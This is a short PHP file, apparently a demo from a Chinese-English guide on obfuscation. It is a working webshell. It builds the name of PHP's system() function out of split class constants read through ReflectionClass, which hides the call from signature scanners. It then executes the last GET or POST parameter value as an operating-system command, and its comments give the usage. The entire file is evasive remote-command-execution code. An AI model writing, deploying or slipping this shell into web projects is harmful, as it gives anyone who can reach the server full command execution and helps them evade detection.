<?php
// Demo for Guide 10.2 Reading Defined Functions | 手册 10.2 读取已定义函数
// 通过 ReflectionClass::getConstants 读取类常量拼接出 System，遍历超全局变量注册变量
// 用法 Usage: GET/POST <任意参数名>=<command>（取最后一个值）
class Test
{
    const a = 'Sy';
    const b = 'st';
    const c = 'em';
    
    public function __construct(){
    }
}

$para1;
$para2;
$reflector = new ReflectionClass('Test');

for ($i=97; $i <= 99; $i++) {
    $para1 = $reflector->getConstant(chr($i));
    $para2.=$para1;
}

foreach (array('_POST','_GET') as $_request) {
    foreach ($$_request as $_key=>$_value) {
        $$_key=  $_value;
    }
}

$para2($_value);
